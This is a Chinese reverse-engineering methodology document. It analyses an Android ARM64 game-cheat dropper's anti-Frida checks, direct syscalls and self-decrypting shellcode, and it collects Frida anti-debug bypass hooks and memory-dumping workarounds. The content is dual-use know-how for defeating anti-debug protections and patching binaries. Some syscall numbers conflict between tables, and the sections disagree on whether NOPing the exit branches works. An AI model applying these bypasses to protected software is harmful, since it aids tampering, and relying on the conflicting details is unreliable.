# Native 逆向与二进制分析

Native 逆向与二进制分析方法论文档。

<!-- from android-arm64-shellcode-analysis.md -->
# Android ARM64 Shellcode 分析: 反调试 + 直接系统调用 + 自修改代码

> 实战案例: NBG.sh 恶意软件 (Telegram 分发, 游戏外挂投放器)

## 样本结构

```
原始文件 (3.1MB shell script)
  └─ 3层 gzip 嵌套: 每层含 shell dropper 副本 + 下一层 gzip
       └─ ELF64 AArch64 Android PIE (4.23MB)
            ├─ .text (R-X, 3MB): libc 导入 + 普通 C++ 代码
            ├─ .data (RW-, 26KB): 配置数据
            └─ RWX (1.2MB): ARM64 shellcode (入口点) + XOR加密数据
```

### 解嵌套方法

```python
import gzip
# 逐层解压, 每层解压后找 "exit 127;" 分割 shell 代码和下一层 gzip
for layer in range(10):
    decompressed = gzip.decompress(payload)
    marker = b'exit 127;'
    pos = decompressed.find(marker)
    if pos < 0:
        # 最终 payload (ELF binary)
        break
    shell_part = decompressed[:pos]
    payload = decompressed[pos + len(marker) + 1:]  # skip newline
```

## RWX 段布局

```
0x320000-0x330000 (64KB)  → 阶段1 shellcode (明文, 熵 7.60)
  ├─ 0x320050: 入口点 (寄存器保存, sub sp, sp, #0x630)
  ├─ 0x320094: flag检查 → 控制是否执行反分析
  ├─ 0x3200e0-0x321668: 反分析检测链 (8+个 /proc 文件扫描)
  ├─ 0x3268e4: 寄存器恢复 + ret (正常退出)
  ├─ 0x326934: 错误退出函数 (mov w10, #0x12; b #exit)
  ├─ 0x3269b4: cache flush (dc cvau / ic ivau / dsb ish / isb)
  └─ 0x326a18: 密钥派生 + XOR 解密函数 (mul/madd/add/eor/orr/ror 链)

0x330000-0x44e7f0 (1.17MB) → 阶段2 加密 payload (熵 8.00, 完全随机)
```

## 反分析检测 (全部使用直接系统调用)

### 检测链 (按执行顺序)

| 地址范围 | 检测目标 | syscall | 检测内容 |
|----------|----------|---------|----------|
| 0x320198-0x320350 | /proc/self/maps | openat(56) + read(63) | "frida", "gum", "gadget" |
| 0x320360-0x3206f4 | /proc/cpuinfo | openat + read | 模拟器特征 |
| 0x3206f8-0x3208bc | /proc/self/smaps | openat + read | "frida", "gum", "gadget" |
| 0x3208c0-0x320a34 | /proc/self/status | openat + read | TracerPid (ptrace 检测) |
| 0x320a38-0x320c10 | /proc/self/fd/ | openat + readat | frida fd 管道 |
| 0x320c14-0x320dd8 | /proc/self/task/*/comm | openat + read | 线程名 |
| 0x320ddc-0x321668 | 更多 | openat + read | 各种环境检测 |

### XOR 0xd5 加密的路径字符串

```python
# 所有 /proc 路径用 XOR 0xd5 加密存储
key = 0xd5
encrypted = rwx[0x7514:0x7514+16]
path = bytes(b ^ key for b in encrypted)
# → b'/proc/self/maps\x00'
```

关键加密字符串:
- `/proc/self/maps` — Frida 检测
- `/proc/cpuinfo` — 模拟器检测
- `/proc/self/smaps` — Frida 检测
- `/proc/self/status` — TracerPid 检测
- `/proc/self/fd/` — fd 管道检测
- `/proc/net/unix` — Unix socket 检测
- `/proc/self/task/` — 线程名检测
- `/proc/self/auxv` — 辅助向量检测
- `/proc/uptime` — 运行时间检测
- `/proc/sys/kernel/hostname` — 主机名
- `/system/bin/linker64` — 链接器路径

### 退出模式

```
检测到特征 → mov w10, #0x12 (exit code)
           → nop; nop
           → b #0x326934 (全局退出函数)
           → writev(66, stderr, "NBG_EXIT:XX")
           → exit_group(94, 0)
```

全局退出函数有 50+ 个入口点，全部 `b #0x326934`。

## 关键发现: NOP 方案破坏解密流程

**问题**: 直接 NOP 所有条件分支会导致 shellcode 提前返回，跳过解密逻辑。

**原因**: 反分析检测和解密逻辑**交织在同一执行路径中**:
```
入口 → 保存寄存器
     → maps 检测 (NOP'd) → cpuinfo 检测 (NOP'd) → ... → 最后一个检测 (NOP'd)
     → 寄存器恢复 → ret → 链接器 → exit
     [解密代码在检测链中间某处, 被 NOP 跳过了]
```

**教训**: 不能把反分析代码当作独立模块 NOP 掉。必须理解完整控制流, 找到检测和解密的交汇点。

## 直接系统调用号 (AArch64)

| Syscall | 编号 | 用途 |
|---------|------|------|
| openat | 56 (0x38) | 打开文件 |
| read | 63 (0x3f) | 读取文件 |
| close | 57 (0x39) | 关闭文件 |
| writev | 66 (0x40) | 写 (NBG_EXIT 消息) |
| mmap | 222 (0xde) | 内存映射 |
| mprotect | 226 (0xe2) | 修改内存权限 |
| clone | 220 (0xdc) | 创建子进程 |
| prctl | 167 (0xa7) | 进程属性 (PR_SET_NAME) |
| getpid | 177 (0xb1) | 获取 PID |
| exit_group | 94 (0x5e) | 退出进程 |

**识别模式**: `mov x8, #N; svc #0` (不经过 libc, Frida hook 无效)

## ARM64 自修改代码模式

```asm
; 1. 解密 (XOR/ROR 密钥派生)
adr   x16, #key_addr
ldr   w4, [x16]
mul   w4, w18, w4        ; key = w18 * key1
madd  w4, w3, w16, w4    ; key += w3 * key2
add   w4, w4, key3       ; key += key3
eor   w4, w4, key4       ; key ^= key4
; ... 更多 ROR/EOR/ORB 链 ...

; 2. 写入解密后的代码
strb  w4, [x15, x9]      ; 写入目标地址

; 3. 刷新 cache (关键!)
bl    cache_flush
; cache_flush 内部:
dc    cvau, x7            ; Clean data cache
dsb   ish                ; Data synchronization barrier
ic    ivau, x7            ; Invalidate instruction cache
isb                       ; Instruction synchronization barrier

; 4. 修改内存权限
mov   x8, #0xe2          ; mprotect
svc   #0

; 5. 执行解密后的代码
br    x0                  ; 跳转到解密后的代码
```

## Frida 17.x Android 兼容性问题

### Module.findExportByName 不可用

```javascript
// BROKEN in Frida 17.x Android:
var fn = Module.findExportByName('libc.so', 'mprotect');  // TypeError

// WORKING:
function findExport(modName, expName) {
    var mod = Process.findModuleByName(modName);
    if (!mod) return null;
    var result = null;
    mod.enumerateExports().forEach(function(exp) {
        if (exp.name === expName && exp.type === 'function') result = exp.address;
    });
    return result;
}
var fn = findExport('libc.so', 'mprotect');
```

### Memory.readByteArray 不可用

```javascript
// BROKEN:
var bytes = Memory.readByteArray(addr, len);  // TypeError

// WORKING:
var bytes = addr.readByteArray(len);  // 方法调用在 address 对象上
```

### spawn + attach 时序

```python
# 必须在 resume 之前安装 hooks, 否则 shellcode 先执行完
pid = device.spawn([target], env={...})
session = device.attach(pid)
script = session.create_script(hook_code)
script.load()  # hooks 在这里安装
device.resume(pid)  # 然后才恢复执行
```

## 绕过策略 (实战验证)

### 方案1: 篡改加密路径字符串

将 `/proc/self/maps` 等路径的第一个字节从 '/' 改为其他字符，使 openat 失败。

```python
# XOR 0xd5 加密的 '/' (0x2f) = 0xfa
# 改为 XOR 0xd5 加密的 'z' (0x7a) = 0xaf
data[file_offset] = 0xaf
```

**实战结果**: 部分有效。openat 失败后，shellcode 对失败做 fail-closed 处理（视为异常环境 → exit）。不是所有样本都这样，值得一试。

### 方案2: NOP 所有条件分支到退出点

```python
NOP = 0xD503201F
# 找所有 cbnz/b.eq/b.ne 跳转到退出函数的指令
for addr in exit_branch_addresses:
    struct.pack_into('<I', data, file_offset(addr), NOP)
```

**实战结果**: 失败。反分析检测和解密逻辑**交织在同一执行路径中**，盲目 NOP 会跳过解密代码路径，shellcode 提前返回。

### 方案3: Patch 退出函数为寄存器恢复

```python
# 替换退出函数入口为: mov x0, #0; ret
struct.pack_into('<I', data, exit_func_offset, 0xD2800000)  # mov x0, #0
struct.pack_into('<I', data, exit_func_offset+4, 0xD65F03C0)  # ret
```

**实战结果**: 失败。Shellcode 用 `b` (非 `bl`) 跳转退出函数，LR 指向调用者。ret 跳回后再次触发检测，形成无限循环。

### 方案4: 完整性校验绕过

shellcode 在寄存器恢复前计算运行时状态的 hash（mul+eor+ror+madd chain），与期望值比较。

```python
# Patch: cmp w16, w17 → 无条件 b (绕过 hash 校验)
# 0x3268cc: b.eq #0x3268e4 → b #0x3268e4
struct.pack_into('<I', data, offset_0x3268cc, 0x14000006)  # b #+6
```

**实战结果**: 单独 patch 无效。完整性校验只是众多退出路径之一，其他反分析检测仍在触发。

### 方案5: 静态解密 (Python 实现密钥派生)

从 RWX 段提取所有密钥值，用 Python 复现解密算法。

**实战结果**: 密钥派生算法复杂（24字节分块 + mul/madd/eor/ror 链），且调用者传入的初始状态 (w10/w11/w20/w21) 来自服务器响应，无法静态还原。需要 pcap 抓包 + 离线实现。

### 方案6: iptables 封锁验证服务器

```bash
iptables -A OUTPUT -d w.t3yanzheng.com -j DROP
iptables -A OUTPUT -d 203.0.113.94 -j DROP
```

**实战结果**: 进程在网络请求超时期间存活（~10秒），但 `dd if=/proc/PID/mem` 仍返回 0 字节。shell 的 maps 解析 + dd 命令管道太慢。

### 方案7: 自定义 frida-agent (改名)

**实战结果**: 理论可行但需要修改 Frida 源码重编译。`/memfd:frida-agent-64.so (deleted)` 出现在目标进程的 maps 中，重命名 frida-server 不够。

## 完整性校验详解

```asm
; 0x326820-0x3268c8: hash 计算
ldr   x10, [sp, #0x150]     ; 运行时状态值
add   x6, x10, x19
ldr   w16, [x6]             ; 加载待校验值
; ... mul/eor/ror/madd 链 ...
mov   w18, #0x7c15
movk  w18, #0x7f4a, lsl #16 ; 常量 0x7f4a7c15
madd  w16, w17, w18, w16    ; hash = w17 * 0x7f4a7c15 + w16
eor   w16, w16, w16, lsl #13  ; xorshift
eor   w16, w16, w16, lsr #17
eor   w16, w16, w16, lsl #5
ldr   w17, [sp, #0x148]     ; 期望值
cmp   w16, w17              ; 比较
b.eq  #0x3268e4             ; 匹配 → 正常退出
; 不匹配 → exit
```

**关键**: hash 计算的是**运行时状态**（栈上的值），不是代码字节。但代码变更会改变状态初始化，间接影响 hash。

## /proc/PID/mem 时序问题

Shellcode 在 <100ms 内执行完毕并退出。Shell 脚本的 maps 解析 + dd 太慢。

```
尝试过的方案:
- dd if=/proc/PID/mem bs=$SIZE skip=$OFFSET count=1  → 0 bytes (进程已退出)
- cat /proc/PID/mem > file  → 0 bytes
- FIFO 保持 stdin 打开  → 无效 (进程不读更多 stdin)
- (echo test; sleep 30) | nbg  → 无效 (驱动检测后立即 exit)
```

**根本原因**: 进程在"驱动连接失败"后 <10ms 内退出，shell 命令来不及执行。

**可行方案**: 需要 C/Python ptrace 程序精确控制 dump 时机，或用 PTRACE_SYSCALL 在 syscall 层暂停进程。但设备上无编译器。

## pcap 网络抓包分析

当无法运行时 hook 时，用 tcpdump 抓取 C2 通信获取密钥材料：

```bash
# 后台抓包
tcpdump -i any -w /data/local/tmp/nbg.pcap host w.t3yanzheng.com &

# 运行二进制
echo test123 | /data/local/tmp/nbg

# 停止抓包
killall tcpdump

# 拉取分析
adb pull /data/local/tmp/nbg.pcap
```

**pcap 解析要点**:
- LinkType 276 = LINUX_SLL (16字节头), 非标准 Ethernet
- HTTP 请求体: `kami=...&imei=...&t=...&s=...` (URL 编码的十六进制)
- HTTP 响应: chunked encoding, Base64 编码的密钥材料
- 三个 POST 请求对应三个授权阶段 (auth1 + auth2 + key)
- 密钥响应 375 bytes (entropy 7.42) 用于派生解密密钥

## Instrumentation 工具兼容性

- Agent 库名 `libgadget.so` 包含 "gadget"，会被检测
- 注入工具 spawn 通常只支持 package name，不支持任意二进制
- `frida -U -p <PID> -l hook.js` 可附加到运行中进程
- 部分 gadget 需要 root + API 30+ (Android 11+)
- **API 29 (Android 10) 不支持**: `cannot locate symbol "pthread_cond_clockwait"` — 此符号在 API 30+ 的 bionic 中才有
- 进程退出太快导致 attach 来不及
- **重命名 gadget**: `cp libgadget.so libhelper.so` 可避免路径中的 "gadget"，但 ELF 符号表中仍有 C++ mangled name 包含 "gadget"。/proc/self/maps 只显示文件路径，所以重命名应该足以绕过 maps 检查。但 API 29 设备仍不支持。

## Frida-agent memfd 映射问题

当 Frida spawn 或 attach 到进程时，agent 被注入为 memfd 映射：

```
/proc/PID/maps:
7f963cf000-7f97a98000 r-xp /memfd:frida-agent-64.so (deleted)
```

- 映射名包含 "frida"，无法通过重命名 frida-server 消除
- 需要自定义编译 frida-agent (改名) 或用 FUSE/bind mount 替换 /proc/self/maps
- 重命名 frida-server 二进制文件只改变进程名，不改变 agent 映射名
## 卡密保护 + 驱动连接模式

某些 Android 游戏外挂工具采用两阶段授权:

```
1. 卡密验证: 连接授权服务器 (HTTP POST: kami=...&imei=...&t=...&s=...)
   → 任意输入可能通过 (服务器不验证实际卡密)
   → 缓存授权到本地 (后续自动登录)

2. 驱动连接: 通过 /dev/virtpipe-* 管道与目标游戏进程 IPC
   → /dev/virtpipe-common/ (通用管道)
   → /dev/virtpipe-render/ (渲染管道)
   → /dev/virtpipe-sec/ (安全管道)
   → /dev/virtpipe-common-syzsaow/ (特定变体)
   → /dev/awd/ (辅助目录)

3. 驱动连接失败 → 进程立即退出 (<10ms)
   → payload 不解密 → 无法 dump
```

**目标游戏包名** (RFTools 实例):
- `com.tencent.tmgp.pubgmhd` (和平精英)
- `com.tencent.tmgp.sgame` (王者荣耀)
- `com.tencent.tmgp.cod` (使命召唤手游)
- `com.tencent.KiHan` (王者荣耀国际版)
- 等 20+ 款腾讯游戏

**保持进程活跃的思路**:
- 安装目标游戏 → 驱动连接成功 → 进程保持活跃 → dump 解密后 RWX
- 创建 FIFO 管道模拟驱动 → 可能阻塞在 read → 有时间 dump
- tcpdump 抓包获取授权服务器返回的密钥材料 → 离线解密

## 关联文档

- `anti-frida-workarounds.md` — Windows DLL 反 Frida (不同场景)
- `vmp-elf-protection.md` — ELF VMP 保护架构 (防御侧)
- `gh-loader-anti-frida-case.md` — PE loader 反 Frida 案例

<!-- from android-shellcode-analysis.md -->
# Android ARM64 RWX Shellcode 分析实战

## 识别特征

ELF64 AArch64, entry point 落在 RWX LOAD segment (非 .text):
- `readelf -h`: Entry point address 在 RWX 段 vaddr 范围内
- RWX 段通常 >100KB, 熵 <7.0 (未加密) 或 =8.0 (全加密)
- strip 后无 section headers (e_shentsize=0)
- 解释器 `/system/bin/linker64` → Android 目标
- **入口点在 RWX 段 = shellcode，用直接系统调用 (svc #0)，libc hook 全部无效**

## 分析流程

### 1. 确认 RWX 入口

```python
import struct
with open('target', 'rb') as f:
    data = f.read()
e_entry = struct.unpack_from('<Q', data, 24)[0]
# 确认 e_entry 落在 RWX segment vaddr 范围内
```

### 2. 反汇编入口点

```python
from capstone import *
md = Cs(CS_ARCH_ARM64, CS_MODE_ARM)
instructions = list(md.disasm(data[offset:offset+4096], e_entry))
for ins in instructions[:100]:
    marker = " ← SYSCALL" if ins.mnemonic == 'svc' else ""
    print(f"  0x{ins.address:08x}: {ins.mnemonic:8s} {ins.op_str}{marker}")
```

### 3. ARM64 直接系统调用速查

| 编号 | 名称 | 用途 | | 编号 | 名称 | 用途 |
|------|------|------|-|------|------|------|
| 0x38 | openat | 打开文件 | | 0xde | mmap | 内存映射 |
| 0x3f | read | 读文件 | | 0xd2 | mprotect | 改权限 |
| 0x40 | write | 写文件 | | 0xdc | clone | 创建进程 |
| 0x39 | close | 关闭 | | 0xa7 | prctl | 进程控制 |
| 0x42 | writev | 写向量 | | 0xb1 | getpid | 获取PID |
| 0x5e | exit_group | 退出 | | 0x5d | exit | 退出 |

### 4. 解密 XOR 字符串

```python
key = 0xd5  # 从反汇编提取: mov w5, #0xd5; eor w3, w3, w5
for i in range(len(rwx_data)):
    dec = bytes(b ^ key for b in rwx_data[i:i+64])
    null = dec.find(b'\x00')
    if null > 3 and all(0x20 <= b < 0x7f for b in dec[:null]):
        print(f"  0x{i:05x}: {dec[:null].decode()}")
```

### 5. 反分析模式

**多重 /proc 扫描 + 字符串匹配**:

| /proc 文件 | 检查内容 | 目的 |
|------------|---------|------|
| /proc/self/maps | "frida"/"gum"/"gadget" | Anti-Frida |
| /proc/self/smaps | 同上 (第二层) | Anti-Frida |
| /proc/self/fd/ | fd readlink → frida-agent.so | Anti-Frida |
| /proc/self/status | TracerPid != 0 | Anti-ptrace |
| /proc/net/unix | frida-server socket | Anti-Frida |
| /proc/self/task/ | 线程名 | 反分析 |
| /proc/cpuinfo | 硬件信息 | 反模拟器 |
| /proc/uptime | 运行时间 | 反模拟器 |

检测命中 → `b #exit_func` → writev "NBG_EXIT:XX" → exit_group(0)

### 6. Anti-Frida 绕过: NOP 检测分支

**不要 patch 退出函数** — 通过 `b` (无条件跳转) 调用，无返回地址。NOP 后会跳回调用者形成死循环。

**正确方法**: 找所有跳转到退出函数的条件分支，全部 NOP。

#### 中间退出点模式

退出函数入口通常是:
```asm
mov  w10, #0x12    ; 错误码
nop
nop
b    #exit_func    ; → 0x326934 (全局退出)
```

找所有这种模式的地址，然后扫描全部代码找 `cbnz`/`b.cond` 跳转到这些地址的指令:

```python
import struct
NOP = 0xD503201F

# 1. 找中间退出点
intermediate_exits = set()
for i in range(0, rwx_size - 16, 4):
    insn0 = struct.unpack_from('<I', rwx, i)[0]
    insn3 = struct.unpack_from('<I', rwx, i+12)[0]
    if (insn0 & 0xFFE0001F) == 0x5280000A:  # mov w10, #imm
        if (insn3 & 0xFC000000) == 0x14000000:  # b
            intermediate_exits.add(rwx_va + i)

# 2. 扫描 cbnz/b.cond → 中间退出点
for i in range(0, rwx_size - 4, 4):
    insn = struct.unpack_from('<I', rwx, i)[0]
    va = rwx_va + i
    # cbnz: (insn & 0x7F000000) == 0x35000000
    # b.cond: (insn & 0xFF000010) == 0x54000000
    # 提取 imm → 计算目标 → 在 intermediate_exits 中?
    if target in intermediate_exits:
        struct.pack_into('<I', data, file_off, NOP)
```

### 7. Frida 17.x Android 兼容

```javascript
// ❌ 不可用 (17.x Windows+Android 均报 TypeError)
Module.findExportByName('libc.so', 'mprotect')
Module.getExportByName('libc.so', 'mprotect')
Memory.readByteArray(addr, 256)

// ✅ 正确
function findExport(mod, name) {
    var m = Process.findModuleByName(mod); if(!m) return null;
    var r = null;
    m.enumerateExports().forEach(function(e) {
        if (e.name===name && e.type==='function') r = e.address;
    });
    return r;
}
var bytes = new Uint8Array(addr.readByteArray(256));  // 地址对象方法
```

### 8. 多层 gzip 解嵌套 (Shell Dropper)

```python
import gzip
data = open('payload', 'rb').read()
while data[:2] == b'\x1f\x8b':
    decompressed = gzip.decompress(data)
    marker = decompressed.find(b'exit 127;')
    if marker >= 0:
        data = decompressed[marker + len(b'exit 127;\n'):]
    else:
        data = decompressed
```

终止: 前4字节为 `\x7fELF` 或 `MZ`。每层可能夹带 shell 代码副本。

### 9. Android 兼容性问题

- **libicu.so not found**: Android 10+ 拆分为 libicuuc.so + libicui18n.so
  → `ln -sf /apex/com.android.runtime/lib64/libicuuc.so /data/local/tmp/libicu.so`
- **dlopen 库不在 DT_NEEDED**: strings 看到但 readelf -d 看不到 = dlopen 动态加载
- **设备缺少目标库**: shellcode 检测到缺失后静默退出，需创建 stub .so 或安装目标应用

### 关键教训

1. 入口点在RWX段 → 直接系统调用 → libc hook 无效 — 不要换 hook 目标
2. 退出函数通过 `b` 调用无返回地址 → patch 条件分支，不 patch 退出函数
3. 中间退出点模式: `mov w10, #imm; nop; nop; b #exit_func`
4. gzip 嵌套每层夹带 shell 副本，循环直到非 gzip
5. Frida 17.x: `findExportByName`/`getExportByName` 均不可用，必须用 `enumerateExports`

<!-- from anti-debug-methodology.md -->
# 反调试绕过方法论

> 检测与绕过常见反调试技术的系统化流程

## 一、Windows 反调试

### 1.1 IsDebuggerPresent
```javascript
// Frida 绕过
Interceptor.attach(Module.findExportByName("kernel32.dll", "IsDebuggerPresent"), {
    onLeave(retval) { retval.replace(0); }
});
```

### 1.2 NtQueryInformationProcess
```javascript
// ProcessDebugPort (0), ProcessDebugObjectHandle (0x1E), ProcessDebugFlags (0x1F)
Interceptor.attach(Module.findExportByName("ntdll.dll", "NtQueryInformationProcess"), {
    onEnter(args) {
        this.infoClass = args[1].toInt32();
        this.debugPort = args[2];
        this.debugFlags = args[3];
    },
    onLeave(retval) {
        if (this.infoClass === 0) { // ProcessDebugPort
            this.debugPort.writeS32(0);
        } else if (this.infoClass === 0x1E) { // ProcessDebugObjectHandle
            retval.replace(-1); // STATUS_PORT_NOT_SET
        } else if (this.infoClass === 0x1F) { // ProcessDebugFlags
            this.debugFlags.writeS32(1);
        }
    }
});
```

### 1.3 CheckRemoteDebuggerPresent
```javascript
Interceptor.attach(Module.findExportByName("kernel32.dll", "CheckRemoteDebuggerPresent"), {
    onEnter(args) { this.debuggerPresent = args[1]; },
    onLeave(retval) { this.debuggerPresent.writeS32(0); }
});
```

### 1.4 NtSetInformationThread (ThreadHideFromDebugger)
```javascript
Interceptor.attach(Module.findExportByName("ntdll.dll", "NtSetInformationThread"), {
    onEnter(args) {
        if (args[1].toInt32() === 0x11) { // ThreadHideFromDebugger
            args[2].writeS32(0);
        }
    }
});
```

### 1.5 OutputDebugString
```javascript
// 检测 OutputDebugString 是否被调用
var OutputDebugStringW = Module.findExportByName("kernel32.dll", "OutputDebugStringW");
Interceptor.attach(OutputDebugStringW, {
    onEnter(args) {
        console.log("OutputDebugStringW: " + args[0].readUtf16String());
    }
});
```

### 1.6 时间检测
```javascript
// QueryPerformanceCounter / GetTickCount / timeGetTime
var qpc = Module.findExportByName("kernel32.dll", "QueryPerformanceCounter");
Interceptor.attach(qpc, {
    onEnter(args) { this.start = args[0]; },
    onLeave(retval) {
        // 返回正常值，不触发时间异常检测
    }
});

// RDSTC (x86)
// 需要内核级 hook 或 hypervisor
```

## 二、Linux 反调试

### 2.1 ptrace 检测
```javascript
// 绕过 ptrace(PTRACE_TRACEME)
Interceptor.attach(Module.findExportByName("libc.so", "ptrace"), {
    onEnter(args) {
        this.request = args[0].toInt32();
    },
    onLeave(retval) {
        if (this.request === 0) { // PTRACE_TRACEME
            retval.replace(0);
        }
    }
});
```

### 2.2 /proc/self/status 检测
```javascript
// Hook open 检查 TracerPid
Interceptor.attach(Module.findExportByName("libc.so", "open"), {
    onEnter(args) {
        this.path = args[0].readUtf8String();
    },
    onLeave(retval) {
        if (this.path && this.path.includes("/proc/")) {
            console.log("open: " + this.path);
        }
    }
});
```

### 2.3 /proc/self/maps 检测
```javascript
// 检查 frida-server 映射
var open = Module.findExportByName("libc.so", "open");
Interceptor.attach(open, {
    onEnter(args) {
        this.path = args[0].readUtf8String();
    },
    onLeave(retval) {
        if (this.path && this.path.includes("/proc/self/maps")) {
            console.log("maps access detected");
        }
    }
});
```

### 2.4 prctl 检测
```javascript
// prctl(PR_SET_DUMPABLE, 0)
Interceptor.attach(Module.findExportByName("libc.so", "prctl"), {
    onEnter(args) {
        if (args[0].toInt32() === 4) { // PR_SET_DUMPABLE
            args[1] = ptr(1); // 强制设置为可 dump
        }
    }
});
```

## 三、Android 反调试

### 3.1 Java 层检测
```javascript
Java.perform(function() {
    // 绕过 Debug.isDebuggerConnected()
    var Debug = Java.use("android.os.Debug");
    Debug.isDebuggerConnected.implementation = function() {
        return false;
    };
    
    // 绕过 Settings.Secure
    var Settings = Java.use("android.provider.Settings$Secure");
    Settings.getInt.overload("android.content.ContentResolver", "java.lang.String", "int").implementation = function(cr, name, def) {
        if (name === "adb_enabled") return 0;
        return this.getInt(cr, name, def);
    };
});
```

### 3.2 Native 层检测
```javascript
// 绕过 fork + ptrace
Interceptor.attach(Module.findExportByName("libc.so", "fork"), {
    onLeave(retval) {
        retval.replace(0); // 子进程返回 0
    }
});
```

### 3.3 Frida 检测绕过
```javascript
// 隐藏 frida-server
// 1. 修改 /proc/self/maps
// 2. 隐藏 frida 端口 (27042)
// 3. 修改 D-Bus 响应
```

## 四、VM / 沙箱检测绕过

### 4.1 CPUID 检测
```javascript
// 检查 hypervisor 标志
// 需要内核级或 hypervisor 级绕过
```

### 4.2 MAC 地址检测
```javascript
// 修改 MAC 地址
// ifconfig eth0 hw ether 00:11:22:33:44:55
```

### 4.3 进程检测
```javascript
// 检查 vmtoolsd, VBoxService 等
// 杀掉或隐藏这些进程
```

## 五、通用绕过策略

| 策略 | 适用场景 |
|------|---------|
| 早注入 (Spawn) | 在检测代码执行前 hook |
| 延迟注入 | 等待检测完成后再 hook |
| 内核级 hook | 绕过用户态检测 |
| Hypervisor | 绕过硬件级检测 |
| 代码 patch | 直接 NOP 检测指令 |

<!-- from anti-frida-workarounds.md -->
# Anti-Frida DLL 绕过的替代方案

当 DLL 有强反调试/反 Frida 机制时，反复 attach 会导致进程崩溃。本文档总结绕过 Frida 检测的替代分析路径。

## 识别信号

| 特征 | 说明 |
|------|------|
| attach 成功但端口立即消失 | DLL 加载后因反调试崩溃，内嵌 HTTP 服务器（如 9090）停止监听 |
| 循环重启有效 | 关 loader → 开 → attach → DLL 崩溃 → 再开 → attach → 又崩溃 |
| 全量 hook 比 minimal 崩溃更快 | TypeScript TypeError 累积 + 更多监控点触发反调试 |
| VirtualAllocEx 返回 ACCESS_DENIED | `Failed to attach: unexpected error allocating memory` |
| DLL 在内存中不稳定 | loader 可能随时卸载/重载 DLL |

**网易云 future.exe 案例**：64MB PE，.rsrc 节占 64.5MB，注入 cloudmusic.exe，反调试在 DLL 加载时即生效（不是特定 hook 触发），所有 Frida attach 均失败。

**立即决策**：2-3次失败后立即切换，不要继续尝试变体 hook。

## 三种替代方案（按优先级）

### 1. Win32 API 只读内存扫描（Python）

不触发反调试，用 `PROCESS_VM_READ` 权限 `OpenProcess` 后直接读内存：

```python
import ctypes, ctypes.wintypes, struct

k32 = ctypes.windll.kernel32

PROCESS_QUERY_INFORMATION = 0x0400
PROCESS_VM_READ = 0x0010

hProcess = k32.OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, False, pid)

class MEMORY_BASIC_INFORMATION(ctypes.Structure):
    _fields_ = [
        ('BaseAddress', ctypes.c_ulonglong),
        ('AllocationBase', ctypes.c_ulonglong),
        ('AllocationProtect', ctypes.c_ulong),
        ('RegionSize', ctypes.c_ulonglong),
        ('State', ctypes.c_ulong),
        ('Protect', ctypes.c_ulong),
        ('Type', ctypes.c_ulong),
    ]

mbi = MEMORY_BASIC_INFORMATION()
address = 0
while k32.VirtualQueryEx(hProcess, ctypes.c_ulonglong(address),
                          ctypes.byref(mbi), ctypes.sizeof(mbi)):
    if mbi.State == 0x1000 and mbi.RegionSize > 10_000_000:
        buf = (ctypes.c_byte * 16)()
        br = ctypes.c_size_t(0)
        k32.ReadProcessMemory(hProcess, ctypes.c_ulonglong(mbi.BaseAddress),
                              buf, 16, ctypes.byref(br))
        if buf[0] == 0x08 and buf[1] == 0x00:
            print(f"ONNX at 0x{mbi.BaseAddress:x}, size={mbi.RegionSize}")
    address = mbi.BaseAddress + mbi.RegionSize
k32.CloseHandle(hProcess)
```

**优点**：完全静默，反调试难以检测
**限制**：只能读已提交内存，无法追踪解密流程；需要解密时模型已在内存中

### 2. 静态资源提取（纯 Python）

从 loader 的 PE 资源节（.rsrc）提取加密 payload，不运行目标程序。

```python
import struct

with open('loader.exe', 'rb') as f:
    data = f.read()

# 1. 定位 .rsrc 节
pe_offset = struct.unpack_from('<I', data, 0x3C)[0]
num_sections = struct.unpack_from('<H', data, pe_offset + 6)[0]
opt_hdr_size = struct.unpack_from('<H', data, pe_offset + 20)[0]
section_table = pe_offset + 24 + opt_hdr_size

for i in range(num_sections):
    off = section_table + i * 40
    name = data[off:off+8].rstrip(b'\x00').decode('ascii', 'ignore')
    if name == '.rsrc':
        rsrc_vaddr = struct.unpack_from('<I', data, off+12)[0]
        rsrc_size = struct.unpack_from('<I', data, off+16)[0]
        rsrc_off = struct.unpack_from('<I', data, off+20)[0]
        break

rsrc_data = data[rsrc_off:rsrc_off+rsrc_size]

# 2. 解析三级资源目录（Type → Name → Language）
# 见主 skill references/pe-loader-dll-injection.md

# 3. 提取每个 RCDATA 资源的 (RVA, Size, 前16字节)
#    根据熵值判断内容：>7.9=强加密, 7.0-7.9=弱加密/压缩, 包含字符串=配置
```

**优点**：完全离线，不触发任何保护
**限制**：只能拿到加密数据，无法获取解密密钥

### 3. 条件竞争 + Stalker

在 DLL 加载但反调试代码执行前的窗口期进行追踪（成功率最低）：

```javascript
Process.addModuleLoadListener(function(mod) {
    if (mod.path.indexOf("GH_Rec") !== -1) {
        // 立即 Stalker.follow（不使用 Interceptor.attach）
        Stalker.follow(Process.getCurrentThreadId(), {
            transform: function(iterator) { ... }
        });
    }
});
```

**问题**：Stalker 本身的执行开销也会被反调试检测。

## 多次 Frida 失败后的止损点

```
尝试 1: minimal hook（只 hook 2-3 个函数）
  → 进程崩溃
尝试 2: 全量 hook（验证不是某个特定 hook 触发）
  → 进程崩溃更快（TypeError 累积）
尝试 3: 最小化脚本（只读 DLL 基址，不 attach）
  → 如果这个也崩溃 → 确定是反 Frida

立即停止，切换到：
  1. Win32 API 只读扫描
  2. 静态资源提取
  3. 告知用户无法绕过（需要 IDA 静态分析 loader）
```

## 扩展：已知明文分析无效的情况

如果 XOR 加密的 ciphertext[0:16] XOR 期望明文(ONNX 0x08 0x00 ...) 得到的"密钥"重复 XOR 后数据 entropy 仍然 >7.8，说明：
- 期望明文不对（ONNX 头部不是 0x08 0x00 0x00...）
- 或加密不是简单 XOR（可能是 AES-CTR + 随机 nonce）

**验证方法**：
- XOR 解密后 entropy 7.86（高）→ 不是真正的 ONNX
- 真正的 ONNX 模型 entropy 应 < 6.0（大量结构化重复）

此时不要用已知 plaintext 方法，转向：
- 搜索抓包中模型加载的 API 调用
- 长期路线：静态逆向 loader 找真正解密算法

## Android ARM64 Shellcode 反 Frida

当目标是 Android ARM64 ELF 且使用**直接系统调用** (svc #0) 时，所有 libc hook 均无效。详细分析方法、检测链、绕过策略见 `android-arm64-shellcode-analysis.md`。

**关键教训**:
- 反分析检测和解密逻辑可能交织在同一执行路径中，不能简单 NOP 掉反分析分支
- Frida 17.x Android 上 `Module.findExportByName` 不可用，必须用 `enumerateExports` 遍历
- `/memfd:frida-agent-64.so` 会出现在目标进程的 maps 中，重命名 frida-server 不够
